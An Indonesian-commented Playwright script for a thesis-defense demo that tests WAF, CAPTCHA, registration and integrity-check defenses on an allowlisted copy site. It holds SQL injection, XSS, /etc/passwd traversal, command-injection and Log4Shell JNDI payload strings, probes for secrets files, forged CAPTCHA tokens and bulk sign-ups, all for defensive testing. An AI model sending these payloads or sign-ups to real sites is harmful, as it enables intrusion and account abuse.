#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Simulasi serangan memakai browser sungguhan (Playwright) untuk demo sidang.

Tujuan: memperlihatkan secara langsung, di depan penguji, bahwa lapisan
pertahanan bekerja ketika situs salinan berada dalam "kondisi ada malware":
  - WAF Cloudflare (L1)  : permintaan berpola serangan dan kata kunci judi diblokir,
                           sedangkan trafik normal lolos (tidak ada salah blokir).
  - CAPTCHA / Turnstile (L2): pendaftaran OJS tanpa jawaban CAPTCHA atau dengan
                           jawaban tidak valid ditolak; widget JS diuji di browser nyata.
  - Trigger database (L3): pendaftaran massal yang lolos tetap tertahan (disabled).
  - M1 / SOC-IR          : berkas penanda webshell yang sudah ditanam terlihat di
                           browser, lalu dilaporkan oleh pemeriksa integritas.

Script ini melengkapi "uji-skripsi.py" (menu W) yang menguji lewat HTTP langsung.
Playwright menambah apa yang tidak bisa dilakukan HTTP biasa: menjalankan JavaScript
widget CAPTCHA/Turnstile, menampilkan halaman blokir Cloudflare, dan merekam layar
(tangkapan gambar + video) sebagai bahan presentasi.

PENTING -- BATAS KEAMANAN:
  * Hanya berjalan ke domain yang tercantum di pengaturan 'salinan_domains'
    (file pengaturan.json milik uji-skripsi.py). Domain lain ditolak mentah.
  * Semua muatan bersifat penanda (teks pola saja), tidak berfungsi: tidak ada
    webshell yang benar-benar jalan, tidak ada eksploit yang memberi akses.
    Penanda webshell hanya berisi komentar PHP kosong, sama seperti skenario S1.
  * Akun uji memakai nama 'ujiskripsi*' dan surel '@example.invalid'.
  * Beri jeda antar permintaan; bukan alat banjir.

Muatan serangan nyata (tangkapan dari penyerang) adalah milik penulis dan tidak
disertakan di sini. Bila ingin memakainya untuk demo, taruh berkasnya sendiri di
folder 'penanda/' pada situs salinan, lalu jalankan skenario 'malware'.

Pemakaian:
  python3 simulasi-serangan.py cek
  python3 simulasi-serangan.py waf            [--rekam] [--tampil]
  python3 simulasi-serangan.py captcha        [--rekam] [--tampil]
  python3 simulasi-serangan.py daftar-massal  [--jumlah 10]
  python3 simulasi-serangan.py idor           [--jumlah 60]
  python3 simulasi-serangan.py malware        [--rekam]
  python3 simulasi-serangan.py semua          [--rekam]

Butuh: pip install playwright && playwright install chromium
"""

import argparse
import datetime
import json
import os
import re
import sys
import time
import urllib.parse

# --------------------------------------------------------------------------- #
# Lokasi data: ikut uji-skripsi.py supaya 'salinan_domains' satu sumber saja.
# --------------------------------------------------------------------------- #
DEFAULT_DATA = "/var/opt/script/tools/lab-reproduksi/.uji-data"
DATA_DIR = os.environ.get("UJI_DATA") or DEFAULT_DATA
if not os.path.isdir(DATA_DIR):
    # saat uji coba di luar server, pakai folder ~/uji-skripsi
    alt = os.path.join(os.path.expanduser("~"), "uji-skripsi")
    if os.path.isdir(alt):
        DATA_DIR = alt
PENGATURAN = os.path.join(DATA_DIR, "pengaturan.json")

HASIL_DIR = os.path.join(DATA_DIR, "simulasi") if os.path.isdir(DATA_DIR) else os.path.join(
    os.path.expanduser("~"), "simulasi-serangan")

JEDA = 0.4  # detik antar permintaan

# --------------------------------------------------------------------------- #
# Pola uji. Cermin ringkas dari POLA_BAWAAN dan NORMAL_UJI di uji-skripsi.py.
# Daftar lengkap tetap diuji lewat HTTP oleh uji-skripsi.py menu W butir 1.
# String di bawah hanyalah TEKS pola untuk memicu aturan WAF; tidak berfungsi.
# --------------------------------------------------------------------------- #
POLA_ADMIN = [
    "/wp-admin/", "/wp-login.php", "/index.php/index/admin",
    "/wp-admin/options-general.php",
]
POLA_UMUM = [
    "/?id=1%20UNION%20SELECT%201,2,3--",          # sqli
    "/?user=admin%27--%20",                        # sqli komentar
    "/?q=%3Cscript%3Ealert(1)%3C/script%3E",       # xss
    "/?q=%3Ciframe%20src%3Dx%3E",                  # xss iframe
    "/?file=../../../../etc/hosts",                # lfi
    "/?file=/etc/passwd",                          # lfi
    "/?cmd=%3Bwhoami",                             # rce rantai perintah
    "/?x=%24%7Bjndi%3Aldap%3A%2F%2Fuji.invalid%2Fa%7D",  # log4shell
    "/.env",                                        # probe
    "/.git/config",                                 # probe
    "/wp-config.php.bak",                            # probe
    "/phpmyadmin/",                                  # probe
    "/wp-content/uploads/wso.php",                   # webshell nama
    "/wp-content/uploads/2026/01/uji.jpg.php",       # webshell ekstensi ganda
    "/wp-content/uploads/uji-skripsi.php",           # webshell php di folder data
]
POLA_PEMINDAI_UA = "sqlmap/1.7 (uji-skripsi)"       # User-Agent pemindai
POLA_JUDOL = [
    "/slot-gacor-hari-ini", "/togel-online-resmi",
    "/situs-judi-online-terpercaya", "/rtp-live-hari-ini",
]
NORMAL = [
    "/", "/robots.txt", "/sitemap.xml", "/?s=berita",
    "/jadwal-kuliah", "/index.php/jurnal/issue/archive",
    "/search?q=keamanan+siber", "/berita/pelatihan-mahasiswa-2026",
]

# Penanda Cloudflare pada halaman blokir (selain kode 403/429/503).
CF_PENANDA = re.compile(
    r"attention required|sorry, you have been blocked|cloudflare|cf-ray|"
    r"ray id|error 1020|access denied|just a moment|checking your browser",
    re.I)


# --------------------------------------------------------------------------- #
def muat_pengaturan():
    try:
        with open(PENGATURAN, "r") as f:
            d = json.load(f)
        return {k: str(v) for k, v in d.items()} if isinstance(d, dict) else {}
    except (OSError, ValueError):
        return {}


def daftar(teks):
    return [x.strip() for x in re.split(r"[,\s]+", teks or "") if x.strip()]


def domain_boleh(S):
    return daftar(S.get("salinan_domains", ""))


def pilih_domain(S):
    doms = domain_boleh(S)
    if not doms:
        print("  Pengaturan 'salinan_domains' masih kosong.")
        print("  Isi dulu lewat uji-skripsi.py menu 8, mis. uji-jurnal.stai-ali.ac.id")
        return None
    if len(doms) == 1:
        return doms[0]
    for i, d in enumerate(doms, 1):
        print("   %d) %s" % (i, d))
    a = input("  Domain salinan yang diuji [nomor atau nama]: ").strip()
    if a.isdigit() and 1 <= int(a) <= len(doms):
        return doms[int(a) - 1]
    return a if a in doms else None


def url_aman(S, url):
    """Benar hanya bila host ada di daftar salinan. Ini satu-satunya gerbang."""
    h = (urllib.parse.urlsplit(url).hostname or "").lower()
    return h in [d.lower() for d in domain_boleh(S)]


def peringatan_domain(dom):
    """Ingatkan bila domain tidak tampak seperti situs salinan."""
    if not re.search(r"(?:^|[.\-])uji(?:[.\-]|$)", dom.lower()):
        print("  [PERHATIAN] '%s' tidak mengandung penanda 'uji'." % dom)
        print("              Pastikan ini benar-benar situs SALINAN, bukan produksi.")


def siapkan_hasil():
    ts = datetime.datetime.now().strftime("%Y%m%d-%H%M%S")
    d = os.path.join(HASIL_DIR, ts)
    os.makedirs(os.path.join(d, "gambar"), exist_ok=True)
    return d, ts


def klasifikasi(status, teks):
    """Kembalikan 'blokir' / 'lolos' / 'gagal' dari respons browser."""
    if status is None:
        return "gagal"
    if status in (403, 429, 503) or (status >= 400 and CF_PENANDA.search(teks or "")):
        return "blokir"
    if status == 0:
        return "gagal"
    return "lolos"


# --------------------------------------------------------------------------- #
def _impor_playwright():
    try:
        from playwright.sync_api import sync_playwright
        return sync_playwright
    except ImportError:
        print("  Playwright belum terpasang. Jalankan:")
        print("    pip install playwright && playwright install chromium")
        sys.exit(2)


def buka_browser(sync_playwright, rekam_dir=None, tampil=False):
    pw = sync_playwright().start()
    browser = pw.chromium.launch(headless=not tampil)
    opsi = {"ignore_https_errors": False,
            "user_agent": "uji-skripsi/1.0 (simulasi sidang; Playwright)"}
    if rekam_dir:
        opsi["record_video_dir"] = rekam_dir
        opsi["record_video_size"] = {"width": 1280, "height": 800}
    ctx = browser.new_context(**opsi)
    ctx.set_default_navigation_timeout(25000)
    return pw, browser, ctx


def kunjungi(page, S, dom, jalur, ua=None):
    """Buka satu URL salinan. Kembalikan (status, teks_singkat)."""
    url = "https://%s%s" % (dom, jalur if jalur.startswith("/") else "/" + jalur)
    if not url_aman(S, url):
        return None, "DITOLAK ALAT: domain di luar daftar salinan"
    try:
        if ua:
            page.set_extra_http_headers({"User-Agent": ua})
        resp = page.goto(url, wait_until="domcontentloaded")
        status = resp.status if resp else 0
        teks = ""
        try:
            teks = page.content()[:6000]
        except Exception:
            pass
        return status, teks
    except Exception as e:
        return 0, "galat: %s" % e
    finally:
        if ua:
            try:
                page.set_extra_http_headers({})
            except Exception:
                pass
        time.sleep(JEDA)


# --------------------------------------------------------------------------- #
# Skenario
# --------------------------------------------------------------------------- #
def skenario_waf(S, dom, ctx, hasil_dir):
    print("\n== WAF Cloudflare (Tabel 4.3) ==")
    print("  Kirim dari IP uji yang BUKAN IP kantor dan bukan daftar putih.")
    page = ctx.new_page()
    kelompok = [
        ("admin", "Akses admin dari luar", [(p, None) for p in POLA_ADMIN]),
        ("umum", "Pola serangan umum", [(p, None) for p in POLA_UMUM] + [("/", POLA_PEMINDAI_UA)]),
        ("judol", "Kata kunci judi", [(p, None) for p in POLA_JUDOL]),
        ("normal", "Trafik normal (pembanding)", [(p, None) for p in NORMAL]),
    ]
    hasil = {}
    salah_blokir = 0
    for kunci, nama, isi in kelompok:
        kirim = blok = lolos = gagal = 0
        for jalur, ua in isi:
            status, teks = kunjungi(page, S, dom, jalur, ua=ua)
            if status is None:
                print("  %s" % teks)
                page.close()
                return None
            kirim += 1
            k = klasifikasi(status, teks)
            blok += (k == "blokir")
            lolos += (k == "lolos")
            gagal += (k == "gagal")
            if kunci == "admin" and jalur == POLA_ADMIN[0] and k == "blokir":
                page.screenshot(path=os.path.join(hasil_dir, "gambar", "waf-blokir-cloudflare.png"))
            if kunci == "normal" and k == "blokir":
                salah_blokir += 1
        pers = (100.0 * blok / kirim) if kirim else 0.0
        print("  %-26s dikirim=%2d diblokir=%2d lolos=%2d gagal=%d  (%.0f%% diblokir)"
              % (nama, kirim, blok, lolos, gagal, pers))
        hasil[kunci] = {"dikirim": kirim, "diblokir": blok, "lolos": lolos, "gagal": gagal}
    if salah_blokir:
        print("  [GAGAL] %d permintaan normal ikut terblokir (false positive)." % salah_blokir)
    else:
        print("  [OK] tidak ada trafik normal yang terblokir.")
    page.close()
    return hasil


def skenario_captcha(S, dom, ctx, hasil_dir):
    print("\n== Pendaftaran OJS dan CAPTCHA/Turnstile (Tabel 4.4/4.5) ==")
    reg = S.get("ojs_register_url", "")
    if not reg or urllib.parse.urlsplit(reg).hostname != dom:
        reg = "https://%s/index.php/jurnal/user/register" % dom
        print("  'ojs_register_url' kosong/berbeda; memakai %s" % reg)
    if not url_aman(S, reg):
        print("  DITOLAK ALAT: domain pendaftaran di luar daftar salinan.")
        return None
    page = ctx.new_page()
    try:
        page.goto(reg, wait_until="domcontentloaded")
    except Exception as e:
        print("  gagal membuka halaman pendaftaran: %s" % e)
        page.close()
        return None
    html = page.content()
    widget = None
    for nama, penanda in (("Cloudflare Turnstile", "challenges.cloudflare.com"),
                          ("reCAPTCHA", "google.com/recaptcha"),
                          ("hCaptcha", "hcaptcha.com"),
                          ("ALTCHA", "altcha")):
        if penanda in html:
            widget = nama
            break
    print("  Widget CAPTCHA terdeteksi: %s" % (widget or "tidak terlihat (periksa halaman)"))
    page.screenshot(path=os.path.join(hasil_dir, "gambar", "ojs-form-daftar.png"))

    hasil = []
    for nama, token in (("tanpa jawaban CAPTCHA", None),
                        ("jawaban CAPTCHA tidak valid", "uji-tidak-valid")):
        try:
            page.goto(reg, wait_until="domcontentloaded")
            uid = "ujiskripsi%s" % datetime.datetime.now().strftime("%H%M%S")
            isian = {"username": uid, "email": "%s@example.invalid" % uid,
                     "givenName": "Uji", "familyName": "Skripsi",
                     os.environ.get("UJI_SANDI", ""): "UjiSkripsi!1", "password2": "UjiSkripsi!1"}
            for nama_field, nilai in isian.items():
                sel = "[name='%s']" % nama_field
                if page.query_selector(sel):
                    page.fill(sel, nilai)
            if page.query_selector("[name='privacyConsent[]']"):
                try:
                    page.check("[name='privacyConsent[]']")
                except Exception:
                    pass
            if token:
                page.evaluate(
                    """(t) => {
                        for (const n of ['g-recaptcha-response','cf-turnstile-response','altcha']) {
                            let el = document.querySelector(`[name="${n}"]`);
                            if (!el) { el = document.createElement('input'); el.type='hidden'; el.name=n;
                                       document.forms[0] && document.forms[0].appendChild(el); }
                            el.value = t;
                        }
                    }""", token)
            tombol = page.query_selector("button[type='submit'], input[type='submit'], [name='register']")
            status_akhir = "tidak ada tombol daftar"
            if tombol:
                try:
                    resp = None
                    with page.expect_navigation(wait_until="domcontentloaded", timeout=15000):
                        tombol.click()
                    teks = page.content()
                    if re.search(r"captcha|turnstile|verifikasi|verification|tidak valid|invalid|gagal|error", teks, re.I):
                        status_akhir = "DITOLAK (muncul pesan verifikasi/galat)"
                    elif re.search(r"terima kasih|thank you|berhasil|activation|aktivasi|konfirmasi", teks, re.I):
                        status_akhir = "LOLOS form (periksa status akun di DB: harus disabled)"
                    else:
                        status_akhir = "tidak jelas (periksa manual)"
                except Exception:
                    status_akhir = "DITOLAK (form tidak berpindah / tertahan)"
            print("  %-28s -> %s" % (nama, status_akhir))
            hasil.append({"skenario": nama, "hasil": status_akhir})
        except Exception as e:
            print("  %-28s -> galat: %s" % (nama, e))
            hasil.append({"skenario": nama, "hasil": "galat: %s" % e})
        time.sleep(JEDA)
    page.screenshot(path=os.path.join(hasil_dir, "gambar", "ojs-captcha-ditolak.png"))
    page.close()
    return {"widget": widget, "percobaan": hasil}


def skenario_daftar_massal(S, dom, ctx, hasil_dir, jumlah):
    print("\n== Pendaftaran massal / bot (S7 bagian web) ==")
    reg = S.get("ojs_register_url", "") or "https://%s/index.php/jurnal/user/register" % dom
    if not url_aman(S, reg):
        print("  DITOLAK ALAT: domain di luar daftar salinan.")
        return None
    page = ctx.new_page()
    diterima = tertahan = 0
    kode = {}
    for i in range(jumlah):
        try:
            resp = page.goto(reg, wait_until="domcontentloaded")
            st = resp.status if resp else 0
            kode[st] = kode.get(st, 0) + 1
            uid = "ujiskripsi%s%d" % (datetime.datetime.now().strftime("%H%M%S"), i)
            for nama_field, nilai in (("username", uid), ("email", "%s@example.invalid" % uid),
                                      ("givenName", "Uji"), ("familyName", "Skripsi"),
                                      ("password", "UjiSkripsi!%d" % i), ("password2", "UjiSkripsi!%d" % i)):
                sel = "[name='%s']" % nama_field
                if page.query_selector(sel):
                    page.fill(sel, nilai)
            tombol = page.query_selector("button[type='submit'], input[type='submit'], [name='register']")
            if tombol:
                try:
                    with page.expect_navigation(wait_until="domcontentloaded", timeout=10000):
                        tombol.click()
                    teks = page.content()
                    if re.search(r"captcha|turnstile|verifikasi|tidak valid|invalid|gagal", teks, re.I):
                        tertahan += 1
                    else:
                        diterima += 1
                except Exception:
                    tertahan += 1
        except Exception:
            kode[0] = kode.get(0, 0) + 1
        time.sleep(JEDA)
    print("  percobaan=%d  tertahan-CAPTCHA=%d  lolos-form=%d  kode=%s"
          % (jumlah, tertahan, diterima, kode))
    print("  Catatan: akun yang lolos form pun harus berstatus disabled karena trigger L3.")
    print("  Periksa: SELECT user_id,username,disabled FROM users ORDER BY user_id DESC LIMIT 20;")
    page.close()
    return {"percobaan": jumlah, "tertahan": tertahan, "lolos_form": diterima, "kode": kode}


def skenario_idor(S, dom, ctx, hasil_dir, jumlah):
    print("\n== Permintaan berurutan (IDOR) dan login berulang (S22) ==")
    page = ctx.new_page()
    awalan = "/index.php/jurnal/article/view/"
    kode = {}
    for i in range(1, jumlah + 1):
        status, _ = kunjungi(page, S, dom, "%s%d" % (awalan, i))
        kode[status] = kode.get(status, 0) + 1
    print("  berurutan %d permintaan: %s" % (jumlah, kode))
    kl = {}
    for i in range(20):
        status, _ = kunjungi(page, S, dom, "/wp-login.php?percobaan=%d" % i)
        kl[status] = kl.get(status, 0) + 1
    print("  login berulang 20x: %s" % kl)
    print("  Lanjut: klasifikasi SOC-IR lewat uji-skripsi.py (skenario S22).")
    page.close()
    return {"berurutan": kode, "login": kl}


def skenario_malware(S, dom, ctx, hasil_dir):
    print("\n== Kondisi 'ada malware' pada situs salinan ==")
    print("  Penanda ditanam lebih dulu oleh uji-skripsi.py skenario S1 (berkas)")
    print("  dan S2/S7 (akun), semuanya penanda tidak berbahaya. Script ini hanya")
    print("  membuka situs yang sudah tertanam penanda, lalu menangkap layarnya.")
    page = ctx.new_page()
    jejak = [
        ("/", "beranda salinan"),
        ("/wp-content/uploads/uji-skripsi-a.php", "penanda webshell (S1a)"),
        ("/wp-content/uploads/app.js.map.php", "penanda ekstensi ganda (S1b)"),
        ("/wp-content/uploads/uji-skripsi-d.gif", "penanda polyglot gambar (S1d)"),
    ]
    temuan = []
    for jalur, ket in jejak:
        status, teks = kunjungi(page, S, dom, jalur)
        if status is None:
            print("  %s" % teks)
            page.close()
            return None
        tampak = (status == 200)
        print("  %-42s status=%s  %s" % (ket, status, "TERLIHAT" if tampak else "tidak ada/diblokir"))
        temuan.append({"jalur": jalur, "ket": ket, "status": status})
        nama_gbr = "malware-" + re.sub(r"[^a-z0-9]+", "-", ket.lower()).strip("-") + ".png"
        try:
            page.screenshot(path=os.path.join(hasil_dir, "gambar", nama_gbr))
        except Exception:
            pass
    page.close()
    print("\n  Sekarang jalankan pemeriksa supaya penanda dilaporkan:")
    print("    sudo /var/opt/script/notify-run.sh web-integrity /var/opt/script/web-integrity-cek.sh")
    print("  Harapan: setiap penanda dilaporkan FAIL dalam satu siklus (Tabel 4.7, M1).")
    print("  Setelah demo, bersihkan dengan langkah 'bersihkan' pada skenario S1.")
    return {"jejak": temuan}


# --------------------------------------------------------------------------- #
def tulis_ringkasan(hasil_dir, ts, dom, data):
    with open(os.path.join(hasil_dir, "hasil.json"), "w") as f:
        json.dump({"waktu": ts, "domain": dom, "hasil": data}, f, indent=2, ensure_ascii=False)
    md = os.path.join(hasil_dir, "ringkasan.md")
    with open(md, "w") as f:
        f.write("# Ringkasan simulasi serangan\n\n")
        f.write("- Waktu: %s\n- Situs salinan: %s\n\n" % (ts, dom))
        for nama, isi in data.items():
            f.write("## %s\n\n```\n%s\n```\n\n" % (nama, json.dumps(isi, indent=2, ensure_ascii=False)))
        f.write("Tangkapan gambar ada di folder `gambar/`. ")
        f.write("Video (bila --rekam) ada di folder `video/`.\n")
    print("\n  Ringkasan : %s" % md)
    print("  Gambar    : %s" % os.path.join(hasil_dir, "gambar"))


def cmd_cek(args):
    S = muat_pengaturan()
    print("Pemeriksaan kesiapan (tidak mengirim apa pun)")
    print("  File pengaturan : %s  (%s)" % (PENGATURAN, "ada" if os.path.exists(PENGATURAN) else "TIDAK ADA"))
    doms = domain_boleh(S)
    print("  salinan_domains : %s" % (", ".join(doms) if doms else "(kosong -- isi dulu)"))
    for d in doms:
        peringatan_domain(d)
    print("  ojs_register_url: %s" % (S.get("ojs_register_url") or "(kosong)"))
    print("  Folder hasil    : %s" % HASIL_DIR)
    sync_playwright = None
    try:
        import importlib.metadata as _md
        import playwright  # noqa
        try:
            versi = _md.version("playwright")
        except Exception:
            versi = "terpasang"
        print("  Playwright      : %s" % versi)
    except ImportError:
        print("  Playwright      : BELUM terpasang (pip install playwright && playwright install chromium)")
    if not doms:
        print("\n  Belum siap: isi 'salinan_domains' lewat uji-skripsi.py menu 8.")
        return 1
    print("\n  Siap. Contoh: python3 simulasi-serangan.py waf --rekam")
    return 0


def jalankan(args, skenario_list):
    S = muat_pengaturan()
    dom = args.domain or pilih_domain(S)
    if not dom:
        return 1
    if dom.lower() not in [d.lower() for d in domain_boleh(S)]:
        print("  DITOLAK: '%s' tidak ada di daftar salinan 'salinan_domains'." % dom)
        return 2
    peringatan_domain(dom)
    if not args.ya:
        jawab = input("  Jalankan simulasi ke situs SALINAN '%s'? [y/T] " % dom).strip().lower()
        if jawab not in ("y", "ya"):
            print("  dibatalkan.")
            return 0
    sync_playwright = _impor_playwright()
    hasil_dir, ts = siapkan_hasil()
    rekam_dir = os.path.join(hasil_dir, "video") if args.rekam else None
    if rekam_dir:
        os.makedirs(rekam_dir, exist_ok=True)
    pw, browser, ctx = buka_browser(sync_playwright, rekam_dir=rekam_dir, tampil=args.tampil)
    data = {}
    try:
        for nama in skenario_list:
            if nama == "waf":
                data["waf"] = skenario_waf(S, dom, ctx, hasil_dir)
            elif nama == "captcha":
                data["captcha"] = skenario_captcha(S, dom, ctx, hasil_dir)
            elif nama == "daftar-massal":
                data["daftar-massal"] = skenario_daftar_massal(S, dom, ctx, hasil_dir, args.jumlah or 10)
            elif nama == "idor":
                data["idor"] = skenario_idor(S, dom, ctx, hasil_dir, args.jumlah or 60)
            elif nama == "malware":
                data["malware"] = skenario_malware(S, dom, ctx, hasil_dir)
    finally:
        ctx.close()
        browser.close()
        pw.stop()
    tulis_ringkasan(hasil_dir, ts, dom, data)
    return 0


def main():
    p = argparse.ArgumentParser(description="Simulasi serangan browser untuk demo sidang (Playwright).")
    sub = p.add_subparsers(dest="perintah", required=True)

    def tambah_opsi(sp):
        sp.add_argument("--domain", help="domain salinan (harus ada di salinan_domains)")
        sp.add_argument("--rekam", action="store_true", help="rekam video tiap skenario")
        sp.add_argument("--tampil", action="store_true", help="tampilkan jendela browser (tidak headless)")
        sp.add_argument("--jumlah", type=int, help="jumlah percobaan (daftar-massal/idor)")
        sp.add_argument("--ya", action="store_true", help="jangan tanya konfirmasi")

    sub.add_parser("cek", help="periksa kesiapan, tidak mengirim apa pun")
    for nama in ("waf", "captcha", "daftar-massal", "idor", "malware", "semua"):
        tambah_opsi(sub.add_parser(nama))
    args = p.parse_args()

    if args.perintah == "cek":
        return cmd_cek(args)
    urutan = {"semua": ["waf", "captcha", "daftar-massal", "idor", "malware"]}.get(
        args.perintah, [args.perintah])
    return jalankan(args, urutan)


if __name__ == "__main__":
    sys.exit(main())
